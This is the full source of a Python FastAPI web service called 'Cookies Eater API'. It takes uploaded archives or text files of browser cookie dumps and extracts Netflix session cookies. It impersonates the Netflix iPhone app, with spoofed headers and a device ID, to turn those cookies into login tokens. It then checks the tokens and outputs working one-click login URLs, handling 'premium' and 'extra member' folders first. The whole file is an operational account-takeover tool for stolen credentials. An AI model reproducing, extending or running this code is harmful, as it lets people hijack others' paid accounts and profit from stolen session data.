import hashlib
import json
import os
import re
import shutil
import subprocess
import tarfile
import tempfile
import threading
import time
import urllib.parse
import uuid
import zipfile
from collections import Counter
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime
from pathlib import Path
from typing import Optional, List

import requests
from fastapi import FastAPI, File, Form, UploadFile, HTTPException
from fastapi.middleware.cors import CORSMiddleware
from fastapi.responses import PlainTextResponse
from urllib3.exceptions import InsecureRequestWarning

requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)

ARCHIVE_EXTENSIONS = (
    ".zip", ".rar", ".7z",
    ".tar", ".tar.gz", ".tgz", ".tar.bz2", ".tbz2", ".tar.xz", ".txz",
)


class UpstashStore:
    def __init__(self):
        self.url = os.environ.get("UPSTASH_REDIS_REST_URL", "").rstrip("/")
        self.token = os.environ.get("UPSTASH_REDIS_REST_TOKEN", "")
        self.enabled = bool(self.url and self.token)

    def _headers(self):
        return {"Authorization": f"Bearer {self.token}"}

    def get(self, key: str) -> Optional[str]:
        if not self.enabled:
            return None
        try:
            r = requests.get(
                f"{self.url}/get/{key}",
                headers=self._headers(),
                timeout=10,
            )
            if r.status_code == 200:
                data = r.json()
                return data.get("result")
        except Exception:
            return None
        return None

    def set(self, key: str, value: str, ttl_seconds: Optional[int] = None) -> bool:
        if not self.enabled:
            return False
        try:
            endpoint = f"{self.url}/set/{key}"
            if ttl_seconds:
                endpoint += f"?EX={int(ttl_seconds)}"
            r = requests.post(
                endpoint,
                data=value.encode("utf-8"),
                headers={**self._headers(), "Content-Type": "application/octet-stream"},
                timeout=10,
            )
            return r.status_code == 200
        except Exception:
            return False


UPSTASH = UpstashStore()


class NetflixTokenScanner:
    def __init__(
        self,
        max_workers=10,
        state_file=None,
        reset_state=False,
        use_cache=True,
        output_dir=None,
        log_cb=None,
        valid_cb=None,
        upstash=None,
    ):
        self.API_URL = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"
        self.QUERY_PARAMS = {
            "appVersion": "15.48.1",
            "config": '{"gamesInTrailersEnabled":"false","isTrailersEvidenceEnabled":"false","cdsMyListSortEnabled":"true","kidsBillboardEnabled":"true","addHorizontalBoxArtToVideoSummariesEnabled":"false","skOverlayTestEnabled":"false","homeFeedTestTVMovieListsEnabled":"false","baselineOnIpadEnabled":"true","trailersVideoIdLoggingFixEnabled":"true","postPlayPreviewsEnabled":"false","bypassContextualAssetsEnabled":"false","roarEnabled":"false","useSeason1AltLabelEnabled":"false","disableCDSSearpZELkorMwhkkpShF5PvT8YnqRCupnLTNG":["searchVideoCarousel"],"cdsSearchHorizontalPaginationEnabled":"true","searchPreQueryGamesEnabled":"true","kidsMyListEnabled":"true","billboardEnabled":"true","useCDSGalleryEnabled":"true","contentWarningEnabled":"true","videosInPopularGamesEnabled":"true","avifFormatEnabled":"false","sharksEnabled":"true"}',
            "device_type": "NFAPPL-02-",
            "esn": "NFAPPL-02-IPHONE8%3D1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
            "idiom": "phone",
            "iosVersion": "15.8.5",
            "isTablet": "false",
            "languages": "en-US",
            "locale": "en-US",
            "maxDeviceWidth": "375",
            "model": "saget",
            "modelType": "IPHONE8-1",
            "odpAware": "true",
            "path": '["account","token","default"]',
            "pathFormat": "graph",
            "pixelDensity": "2.0",
            "progressive": "false",
            "responseFormat": "json",
        }
        self.BASE_HEADERS = {
            "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
            "x-netflix.request.attempt": "1",
            "x-netflix.request.client.user.guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
            "x-netflix.context.profile-guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
            "x-netflix.request.routing": '{"path":"/nq/mobile/nqios/~15.48.0/user","control_tag":"iosui_argo"}',
            "x-netflix.context.app-version": "15.48.1",
            "x-netflix.argo.translated": "true",
            "x-netflix.context.form-factor": "phone",
            "x-netflix.context.sdk-version": "2012.4",
            "x-netflix.client.appversion": "15.48.1",
            "x-netflix.context.max-device-width": "375",
            "x-netflix.context.ab-tests": "",
            "x-netflix.tracing.cl.useractionid": "4DC655F2-9C3C-4343-8229-CA1B003C3053",
            "x-netflix.client.type": "argo",
            "x-netflix.client.ftl.esn": "NFAPPL-02-IPHONE8=1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
            "x-netflix.context.locales": "en-US",
            "x-netflix.context.top-level-uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
            "x-netflix.client.iosversion": "15.8.5",
            "accept-language": "en-US;q=1",
            "x-netflix.argo.abtests": "",
            "x-netflix.context.os-version": "15.8.5",
            "x-netflix.request.client.context": '{"appState":"foreground"}',
            "x-netflix.context.ui-flavor": "argo",
            "x-netflix.argo.nfnsm": "9",
            "x-netflix.context.pixel-density": "2.0",
            "x-netflix.request.toplevel.uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
            "x-netflix.request.client.timezoneid": "UTC",
        }
        self.COOKIE_KEYS = ("NetflixId", "SecureNetflixId", "nfvdid", "OptanonConsent")
        self.REQUIRED_COOKIE = "NetflixId"

        self.max_workers = max_workers
        self.use_cache = use_cache
        self.thread_local = threading.local()
        self.upstash = upstash if upstash is not None else UPSTASH
        self.log_cb = log_cb
        self.valid_cb = valid_cb
        self.output_dir = output_dir or "."

        self.state_file = state_file or os.path.join(
            os.path.dirname(os.path.abspath(__file__)), ".scanner_state.json"
        )
        self.state_lock = threading.Lock()
        self.state = self._load_state()
        if reset_state:
            self.state = {"processed_hashes": {}}
            self._save_state()
            self._log("[INFO] State reset.")
        self._last_state_save = time.time()

        self.output_lock = threading.Lock()
        self.output_file = None
        self.output_path = None

        self.valid_results = []
        self.failed_results = []
        self.skipped_results = []

    def _log(self, msg: str):
        print(msg, flush=True)
        if self.log_cb:
            try:
                self.log_cb(msg)
            except Exception:
                pass

    def _load_state(self):
        if getattr(self, "upstash", None) and self.upstash.enabled:
            raw = self.upstash.get("cookies_eater_netflix_state")
            if raw:
                try:
                    data = json.loads(raw)
                    if isinstance(data, dict) and "processed_hashes" in data:
                        return data
                except Exception:
                    pass

        if os.path.exists(self.state_file):
            try:
                with open(self.state_file, "r", encoding="utf-8") as f:
                    data = json.load(f)
                if isinstance(data, dict) and "processed_hashes" in data:
                    return data
            except Exception:
                pass
        return {"processed_hashes": {}}

    def _save_state_unlocked(self):
        payload = json.dumps(self.state)
        try:
            tmp = self.state_file + ".tmp"
            with open(tmp, "w", encoding="utf-8") as f:
                f.write(payload)
            os.replace(tmp, self.state_file)
            self._last_state_save = time.time()
        except Exception as e:
            print(f"[WARN] Could not save state locally: {e}", flush=True)

        if getattr(self, "upstash", None) and self.upstash.enabled:
            try:
                self.upstash.set("cookies_eater_netflix_state", payload)
            except Exception as e:
                print(f"[WARN] Could not save state to Upstash: {e}", flush=True)

    def _save_state(self):
        with self.state_lock:
            self._save_state_unlocked()

    def _compute_file_hash(self, file_path):
        h = hashlib.sha256()
        with open(file_path, "rb") as f:
            for chunk in iter(lambda: f.read(8192), b""):
                h.update(chunk)
        return h.hexdigest()

    def _is_already_processed(self, file_hash):
        return file_hash in self.state["processed_hashes"]

    def _mark_processed(self, file_hash, summary):
        with self.state_lock:
            self.state["processed_hashes"][file_hash] = summary
            if time.time() - self._last_state_save >= 5:
                self._save_state_unlocked()

    def _get_session(self):
        if not hasattr(self.thread_local, "session"):
            self.thread_local.session = requests.Session()
        return self.thread_local.session

    def _init_output_file(self):
        run_id = datetime.now().strftime("%Y%m%d_%H%M%S")
        filename = f"valid_netflix_tokens_{run_id}.txt"
        self.output_path = os.path.join(self.output_dir, filename)
        self.output_file = open(self.output_path, "w", encoding="utf-8")
        self.output_file.write("Netflix Token Scan Results\n")
        self.output_file.write(
            f"Run started: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n"
        )
        self.output_file.write("=" * 60 + "\n\n")
        self.output_file.flush()
        self._log(f"[INFO] Live output file: {filename}")

    def _append_valid_result(self, result):
        with self.output_lock:
            idx = len(self.valid_results) + 1
            self.valid_results.append(result)
            self.output_file.write(f"[{idx}] {result['relative_path']}\n")
            self.output_file.write(f"    Source: {result['source']}\n")
            self.output_file.write(f"    Expiry: {result['expiry']}\n")
            self.output_file.write(f"    URL:    {result['url']}\n\n")
            self.output_file.flush()
        if self.valid_cb:
            try:
                self.valid_cb(result)
            except Exception:
                pass

    def _close_output_file(self):
        with self.output_lock:
            if self.output_file:
                self.output_file.write("=" * 60 + "\n")
                self.output_file.write(
                    f"Run finished: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n"
                )
                self.output_file.write(f"Total valid:   {len(self.valid_results)}\n")
                self.output_file.write(f"Total invalid: {len(self.failed_results)}\n")
                self.output_file.write(f"Total skipped: {len(self.skipped_results)}\n")
                self.output_file.close()
                self.output_file = None

    def _folder_priority(self, folder_name):
        name = folder_name.lower()
        if ("extra" in name and "member" in name) or \
           "extra member" in name or "extra-member" in name or "extra_member" in name:
            return 1
        if "premium" in name:
            return 2
        if "standard" in name:
            return 3
        if "basic" in name:
            return 4
        return 5

    def _get_file_priority(self, relative_path):
        parts = Path(relative_path).parts
        for part in reversed(parts[:-1]):
            score = self._folder_priority(part)
            if score < 5:
                return score
        if parts:
            stem = Path(parts[-1]).stem
            score = self._folder_priority(stem)
            if score < 5:
                return score
        return 5

    def _is_archive(self, path):
        lower = path.lower()
        return any(lower.endswith(ext) for ext in ARCHIVE_EXTENSIONS)

    def _extract_archive(self, archive_path, temp_dir):
        lower = archive_path.lower()

        if lower.endswith(".zip"):
            try:
                with zipfile.ZipFile(archive_path, "r") as z:
                    z.extractall(temp_dir)
                return True
            except Exception as e:
                self._log(f"[WARN] zipfile failed: {e}")

        if lower.endswith((
            ".tar", ".tar.gz", ".tgz",
            ".tar.bz2", ".tbz2", ".tar.xz", ".txz",
        )):
            try:
                with tarfile.open(archive_path) as t:
                    t.extractall(temp_dir)
                return True
            except Exception as e:
                self._log(f"[WARN] tarfile failed: {e}")

        try:
            import packport
        except ImportError:
            packport = None
            self._log("[INFO] packport not installed; falling back...")

        if packport is not None:
            try:
                packport.extract(archive_path, temp_dir)
                self._log("[INFO] Extracted via packport (pure Python, no external tool)")
                return True
            except Exception as e:
                self._log(f"[WARN] packport failed: {e}")

        if lower.endswith(".rar"):
            try:
                import rarfile
                with rarfile.RarFile(archive_path) as r:
                    r.extractall(temp_dir)
                return True
            except ImportError:
                self._log("[INFO] rarfile not installed")
            except Exception as e:
                self._log(f"[WARN] rarfile failed: {e}")

        try:
            import py7zr
            with py7zr.SevenZipFile(archive_path, mode="r") as z:
                z.extractall(path=temp_dir)
            return True
        except ImportError:
            pass
        except Exception as e:
            self._log(f"[WARN] py7zr failed: {e}")

        for cmd in (
            ["7z", "x", archive_path, f"-o{temp_dir}", "-y"],
            ["7zz", "x", archive_path, f"-o{temp_dir}", "-y"],
            ["unrar", "x", "-o+", archive_path, temp_dir + os.sep],
            ["bsdtar", "-xf", archive_path, "-C", temp_dir],
        ):
            try:
                res = subprocess.run(cmd, capture_output=True, timeout=600)
                if res.returncode == 0:
                    self._log(f"[INFO] Extracted via {' '.join(cmd[:2])}")
                    return True
            except FileNotFoundError:
                continue
            except subprocess.TimeoutExpired:
                self._log(f"[WARN] {cmd[0]} timed out")
                continue
            except Exception:
                continue

        return False

    def _decode_cookie_value(self, value):
        if isinstance(value, str) and "%" in value:
            try:
                return urllib.parse.unquote(value)
            except Exception:
                return value
        return value

    def parse_netscape_cookie_line(self, line):
        parts = line.strip().split("\t")
        if len(parts) >= 7:
            return {parts[5]: parts[6]}
        return {}

    def extract_cookies_from_text(self, text):
        cookie_dict = {}

        for raw_line in text.splitlines():
            line = raw_line.strip()
            if not line or line.startswith("#"):
                continue
            cookie_dict.update(self.parse_netscape_cookie_line(line))

        try:
            data = json.loads(text)
            if isinstance(data, list):
                for cookie in data:
                    if not isinstance(cookie, dict):
                        continue
                    name, value = cookie.get("name"), cookie.get("value")
                    if name in self.COOKIE_KEYS and isinstance(value, str):
                        cookie_dict[name] = self._decode_cookie_value(value)
            elif isinstance(data, dict):
                if any(k in data for k in self.COOKIE_KEYS):
                    for key in self.COOKIE_KEYS:
                        v = data.get(key)
                        if isinstance(v, str):
                            cookie_dict[key] = self._decode_cookie_value(v)
                elif isinstance(data.get("cookies"), list):
                    for cookie in data["cookies"]:
                        if not isinstance(cookie, dict):
                            continue
                        name, value = cookie.get("name"), cookie.get("value")
                        if name in self.COOKIE_KEYS and isinstance(value, str):
                            cookie_dict[name] = self._decode_cookie_value(value)
        except (json.JSONDecodeError, TypeError, ValueError):
            pass

        for key in self.COOKIE_KEYS:
            if key in cookie_dict:
                continue
            m = re.search(rf"(?<!\w){re.escape(key)}=([^;,\s]+)", text)
            if m:
                cookie_dict[key] = self._decode_cookie_value(m.group(1))

        return cookie_dict

    def generate_token(self, cookie_dict):
        netflix_id = cookie_dict.get(self.REQUIRED_COOKIE)
        if not netflix_id:
            return None, None

        headers = dict(self.BASE_HEADERS)
        headers["Cookie"] = f"NetflixId={netflix_id}"

        try:
            session = self._get_session()
            session.cookies.clear()
            response = session.get(
                self.API_URL,
                params=self.QUERY_PARAMS,
                headers=headers,
                timeout=30,
                verify=False,
            )
            response.raise_for_status()
            data = response.json()

            token_data = (
                (((data.get("value") or {}).get("account") or {}).get("token") or {}).get("default")
                or {}
            )
            token = token_data.get("token")
            expires = token_data.get("expires")

            if not token:
                return None, None
            if isinstance(expires, int) and len(str(expires)) == 13:
                expires //= 1000
            return token, expires
        except Exception:
            return None, None

    def validate_token(self, token):
        if not token:
            return False

        session = requests.Session()
        headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                          "AppleWebKit/537.36 (KHTML, like Gecko) "
                          "Chrome/120.0.0.0 Safari/537.36"
        }
        try:
            resp = session.get(
                f"https://www.netflix.com/?nftoken={urllib.parse.quote(token)}",
                headers=headers,
                timeout=20,
                verify=False,
                allow_redirects=True,
            )
            if "NetflixId" in session.cookies:
                return True
            final_url = resp.url.lower()
            if "/login" in final_url or "/signin" in final_url:
                return False
            if any(seg in final_url for seg in (
                "/browse", "/profiles", "/account", "/your-account",
                "/switchprofile", "/manageprofiles",
            )):
                return True
            return False
        except Exception:
            return False

    def process_file(self, file_path, source_label, relative_path):
        try:
            file_hash = self._compute_file_hash(file_path)

            if self.use_cache and self._is_already_processed(file_hash):
                prev = self.state["processed_hashes"][file_hash]
                self.skipped_results.append({
                    "relative_path": relative_path,
                    "source": source_label,
                    "previous_status": prev.get("status", "?"),
                })
                self._log(f"[CACHED]  {relative_path} (previously {prev.get('status', '?')})")
                return

            with open(file_path, "r", encoding="utf-8", errors="ignore") as f:
                content = f.read()

            if not content.strip():
                self._log(f"[SKIP]    Empty: {relative_path}")
                self._mark_processed(file_hash, {"status": "empty"})
                return

            cookie_dict = self.extract_cookies_from_text(content)
            if not cookie_dict or self.REQUIRED_COOKIE not in cookie_dict:
                self._log(f"[SKIP]    No NetflixId: {relative_path}")
                self._mark_processed(file_hash, {"status": "no_cookie"})
                return

            token, expires = self.generate_token(cookie_dict)
            if not token:
                self._log(f"[FAIL]    No token: {relative_path}")
                self._mark_processed(file_hash, {"status": "no_token"})
                return

            is_valid = self.validate_token(token)

            expiry_str = "Unknown"
            if isinstance(expires, (int, float)):
                try:
                    expiry_str = datetime.fromtimestamp(expires).strftime("%Y-%m-%d %H:%M:%S")
                except Exception:
                    expiry_str = str(expires)

            result = {
                "url": f"https://netflix.com/?nftoken={token}",
                "source": source_label,
                "relative_path": relative_path,
                "expiry": expiry_str,
            }

            if is_valid:
                self._append_valid_result(result)
                self._log(f"[OK]      {relative_path}")
                self._log(f"          URL: {result['url']}")
                self._mark_processed(file_hash, {
                    "status": "valid", "url": result["url"], "expiry": expiry_str,
                })
            else:
                self.failed_results.append(result)
                self._log(f"[INVALID] {relative_path}")
                self._mark_processed(file_hash, {"status": "invalid", "expiry": expiry_str})

        except Exception as e:
            self._log(f"[ERROR] {file_path}: {e}")

    def find_txt_files(self, source_path):
        txt_files = []
        if os.path.isdir(source_path):
            for root, _, files in os.walk(source_path):
                for file in sorted(files):
                    if file.lower().endswith(".txt"):
                        txt_files.append(os.path.join(root, file))
        return txt_files

    def scan_input(self, input_path):
        input_path = str(input_path)
        self._init_output_file()

        try:
            if self._is_archive(input_path):
                self._log(f"\n=== ARCHIVE: {os.path.basename(input_path)} ===")
                temp_dir = tempfile.mkdtemp()
                try:
                    if not self._extract_archive(input_path, temp_dir):
                        self._log(f"[ERROR] Could not extract {input_path}")
                        return
                    txt_files = self.find_txt_files(temp_dir)
                    self._log(f"[INFO] Found {len(txt_files)} .txt file(s) inside archive")
                    source_label = f"ARCHIVE: {os.path.basename(input_path)}"
                    entries = [
                        (f, source_label, os.path.relpath(f, temp_dir))
                        for f in txt_files
                    ]
                    self._process_entries(entries)
                finally:
                    shutil.rmtree(temp_dir, ignore_errors=True)

            elif os.path.isdir(input_path):
                self._log(f"\n=== DIRECTORY: {os.path.basename(os.path.abspath(input_path))} ===")
                txt_files = self.find_txt_files(input_path)
                self._log(f"[INFO] Found {len(txt_files)} .txt file(s)")
                source_label = f"DIR: {os.path.basename(os.path.abspath(input_path))}"
                entries = [
                    (f, source_label, os.path.relpath(f, input_path))
                    for f in txt_files
                ]
                self._process_entries(entries)

            elif os.path.isfile(input_path):
                self._log(f"\n=== FILE: {os.path.basename(input_path)} ===")
                self._process_entries([
                    (input_path, "FILE", os.path.basename(input_path))
                ])

            else:
                self._log(f"[ERROR] Path not found: {input_path}")

        finally:
            self._close_output_file()
            self._save_state()

    def _process_entries(self, entries):
        if not entries:
            return

        entries.sort(key=lambda e: (self._get_file_priority(e[2]), e[2]))

        dist = Counter(self._get_file_priority(e[2]) for e in entries)
        self._log(f"[INFO] Priority distribution: {dict(sorted(dist.items()))}")
        self._log(f"[INFO] Starting {self.max_workers} concurrent workers...")

        with ThreadPoolExecutor(max_workers=self.max_workers) as executor:
            futures = [executor.submit(self.process_file, *e) for e in entries]
            for future in as_completed(futures):
                try:
                    future.result()
                except Exception as e:
                    self._log(f"[ERROR] Worker: {e}")

    def print_results(self):
        self._log("\n" + "=" * 60)
        self._log(
            f"SUMMARY: {len(self.valid_results)} valid, "
            f"{len(self.failed_results)} invalid, "
            f"{len(self.skipped_results)} skipped (already processed)"
        )
        self._log("=" * 60)
        if self.output_path:
            self._log(f"Live output file: {os.path.basename(self.output_path)}")
        if not self.valid_results:
            self._log("\nNo new valid tokens found in this run.")
            if self.skipped_results:
                self._log(
                    f"({len(self.skipped_results)} files were skipped as already processed. "
                    f"Use reset_state to clear the cache.)"
                )


app = FastAPI(title="Cookies Eater API", version="1.0.0")

app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_credentials=False,
    allow_methods=["*"],
    allow_headers=["*"],
)

JOBS = {}
JOBS_LOCK = threading.Lock()
SCAN_SEMAPHORE = threading.Semaphore(1)
MAX_LOGS_PER_JOB = 800


def _safe_relpath(p: str) -> str:
    p = (p or "").replace("\\", "/")
    parts = [x for x in p.split("/") if x and x not in (".", "..")]
    if not parts:
        return "file.txt"
    return os.path.join(*parts)


def _save_job_to_upstash(job_id: str, data: dict):
    if UPSTASH.enabled:
        try:
            UPSTASH.set(f"cookies_eater_job_{job_id}", json.dumps(data), ttl_seconds=86400)
        except Exception:
            pass


def _load_job_from_upstash(job_id: str) -> Optional[dict]:
    if UPSTASH.enabled:
        raw = UPSTASH.get(f"cookies_eater_job_{job_id}")
        if raw:
            try:
                return json.loads(raw)
            except Exception:
                return None
    return None


def _run_scan_job(
    job_id: str,
    work_dir: str,
    input_path: str,
    workers: int,
    use_cache: bool,
    reset_state: bool,
):
    job = JOBS[job_id]

    def log_cb(msg: str):
        with JOBS_LOCK:
            logs = job["logs"]
            logs.append({
                "t": datetime.now().strftime("%H:%M:%S"),
                "msg": msg,
            })
            if len(logs) > MAX_LOGS_PER_JOB:
                del logs[: len(logs) - MAX_LOGS_PER_JOB]

    def valid_cb(res: dict):
        with JOBS_LOCK:
            job["valid_results"].append(res)
            job["stats"]["valid"] = len(job["valid_results"])

    acquired = SCAN_SEMAPHORE.acquire(blocking=False)
    if not acquired:
        log_cb("[INFO] Another scan is running on this free instance. Waiting in queue...")
        SCAN_SEMAPHORE.acquire()
        log_cb("[INFO] Queue slot acquired. Starting scan...")

    try:
        with JOBS_LOCK:
            job["status"] = "running"
            job["started_at"] = datetime.now().isoformat()

        log_cb("[INFO] Backend started scanning uploaded input...")

        scanner = NetflixTokenScanner(
            max_workers=workers,
            reset_state=reset_state,
            use_cache=use_cache,
            output_dir=work_dir,
            log_cb=log_cb,
            valid_cb=valid_cb,
            upstash=UPSTASH,
        )
        scanner.scan_input(input_path)
        scanner.print_results()

        output_filename = os.path.basename(scanner.output_path) if scanner.output_path else "valid_netflix_tokens.txt"
        output_txt = ""
        if scanner.output_path and os.path.exists(scanner.output_path):
            try:
                with open(scanner.output_path, "r", encoding="utf-8") as f:
                    output_txt = f.read()
            except Exception:
                pass

        with JOBS_LOCK:
            job["status"] = "completed"
            job["finished_at"] = datetime.now().isoformat()
            job["valid_results"] = scanner.valid_results
            job["stats"] = {
                "valid": len(scanner.valid_results),
                "invalid": len(scanner.failed_results),
                "skipped": len(scanner.skipped_results),
            }
            job["output_filename"] = output_filename
            job["output_txt"] = output_txt

        snapshot = {
            "job_id": job_id,
            "status": "completed",
            "stats": job["stats"],
            "valid_results": job["valid_results"],
            "output_filename": output_filename,
            "output_txt": output_txt,
            "logs": job["logs"],
            "finished_at": job["finished_at"],
        }
        _save_job_to_upstash(job_id, snapshot)

    except Exception as e:
        with JOBS_LOCK:
            job["status"] = "failed"
            job["error"] = str(e)
            job["finished_at"] = datetime.now().isoformat()
        log_cb(f"[ERROR] Job failed: {e}")
    finally:
        try:
            SCAN_SEMAPHORE.release()
        except Exception:
            pass
        shutil.rmtree(work_dir, ignore_errors=True)


@app.get("/")
def root():
    return {
        "service": "Cookies Eater API",
        "status": "ok",
        "endpoints": {
            "health": "/api/health",
            "scan": "POST /api/scan",
            "job": "GET /api/jobs/{job_id}",
            "download": "GET /api/jobs/{job_id}/download",
        },
    }


@app.get("/api/health")
def health():
    active_jobs = sum(1 for j in JOBS.values() if j.get("status") in ("queued", "running"))
    return {
        "status": "ok",
        "upstash_connected": UPSTASH.enabled,
        "active_jobs": active_jobs,
        "time": datetime.now().isoformat(),
    }


@app.post("/api/scan")
async def start_scan(
    archive: Optional[UploadFile] = File(default=None),
    files: Optional[List[UploadFile]] = File(default=None),
    relative_paths: Optional[str] = Form(default=None),
    workers: int = Form(default=10),
    use_cache: bool = Form(default=True),
    reset_state: bool = Form(default=False),
):
    if archive is None and not files:
        raise HTTPException(status_code=400, detail="Upload an archive (.zip/.rar/.7z/.tar) or one/more .txt files.")

    workers = max(1, min(int(workers or 10), 20))
    work_dir = tempfile.mkdtemp(prefix="cookies_eater_")
    input_path = None
    label = "upload"

    try:
        if archive is not None:
            orig_name = os.path.basename(archive.filename or "upload.zip")
            saved_path = os.path.join(work_dir, orig_name)
            with open(saved_path, "wb") as f:
                while True:
                    chunk = await archive.read(1024 * 1024)
                    if not chunk:
                        break
                    f.write(chunk)
            input_path = saved_path
            label = orig_name
        else:
            rel_list = []
            if relative_paths:
                try:
                    parsed = json.loads(relative_paths)
                    if isinstance(parsed, list):
                        rel_list = parsed
                except Exception:
                    rel_list = []

            uploads_dir = os.path.join(work_dir, "uploads")
            os.makedirs(uploads_dir, exist_ok=True)

            for idx, up in enumerate(files):
                raw_rel = rel_list[idx] if idx < len(rel_list) else (up.filename or f"file_{idx}.txt")
                safe_rel = _safe_relpath(raw_rel)
                dest = os.path.join(uploads_dir, safe_rel)
                os.makedirs(os.path.dirname(dest), exist_ok=True)
                with open(dest, "wb") as f:
                    while True:
                        chunk = await up.read(1024 * 1024)
                        if not chunk:
                            break
                        f.write(chunk)

            txt_files = []
            for r, _, fs in os.walk(uploads_dir):
                for fn in fs:
                    if fn.lower().endswith(".txt"):
                        txt_files.append(os.path.join(r, fn))

            if not txt_files:
                raise HTTPException(status_code=400, detail="No .txt files found in upload.")

            if len(txt_files) == 1 and len(rel_list) <= 1:
                input_path = txt_files[0]
                label = os.path.basename(txt_files[0])
            else:
                input_path = uploads_dir
                label = "folder_upload"

    except HTTPException:
        shutil.rmtree(work_dir, ignore_errors=True)
        raise
    except Exception as e:
        shutil.rmtree(work_dir, ignore_errors=True)
        raise HTTPException(status_code=500, detail=f"Upload failed: {e}")

    job_id = uuid.uuid4().hex[:12]
    job = {
        "job_id": job_id,
        "status": "queued",
        "created_at": datetime.now().isoformat(),
        "started_at": None,
        "finished_at": None,
        "input_label": label,
        "logs": [],
        "valid_results": [],
        "stats": {"valid": 0, "invalid": 0, "skipped": 0},
        "output_filename": None,
        "output_txt": None,
        "error": None,
    }
    with JOBS_LOCK:
        JOBS[job_id] = job

    t = threading.Thread(
        target=_run_scan_job,
        args=(job_id, work_dir, input_path, workers, use_cache, reset_state),
        daemon=True,
    )
    t.start()

    return {
        "job_id": job_id,
        "status": "queued",
        "input_label": label,
        "poll_url": f"/api/jobs/{job_id}",
    }


@app.get("/api/jobs/{job_id}")
def get_job(job_id: str):
    with JOBS_LOCK:
        job = JOBS.get(job_id)

    if job is None:
        remote = _load_job_from_upstash(job_id)
        if remote:
            return remote
        raise HTTPException(status_code=404, detail="Job not found or expired.")

    with JOBS_LOCK:
        return {
            "job_id": job_id,
            "status": job["status"],
            "input_label": job.get("input_label"),
            "created_at": job.get("created_at"),
            "started_at": job.get("started_at"),
            "finished_at": job.get("finished_at"),
            "logs": job["logs"],
            "valid_results": job["valid_results"],
            "stats": job["stats"],
            "output_filename": job.get("output_filename"),
            "error": job.get("error"),
        }


@app.get("/api/jobs/{job_id}/download")
def download_job(job_id: str):
    with JOBS_LOCK:
        job = JOBS.get(job_id)

    if job is None:
        remote = _load_job_from_upstash(job_id)
        if remote and remote.get("output_txt"):
            return PlainTextResponse(
                remote["output_txt"],
                headers={
                    "Content-Disposition": f'attachment; filename="{remote.get("output_filename") or "valid_netflix_tokens.txt"}"'
                },
            )
        raise HTTPException(status_code=404, detail="Job or output not found.")

    if not job.get("output_txt"):
        raise HTTPException(status_code=409, detail="Job not finished yet or no output.")

    fname = job.get("output_filename") or "valid_netflix_tokens.txt"
    return PlainTextResponse(
        job["output_txt"],
        headers={"Content-Disposition": f'attachment; filename="{fname}"'},
    )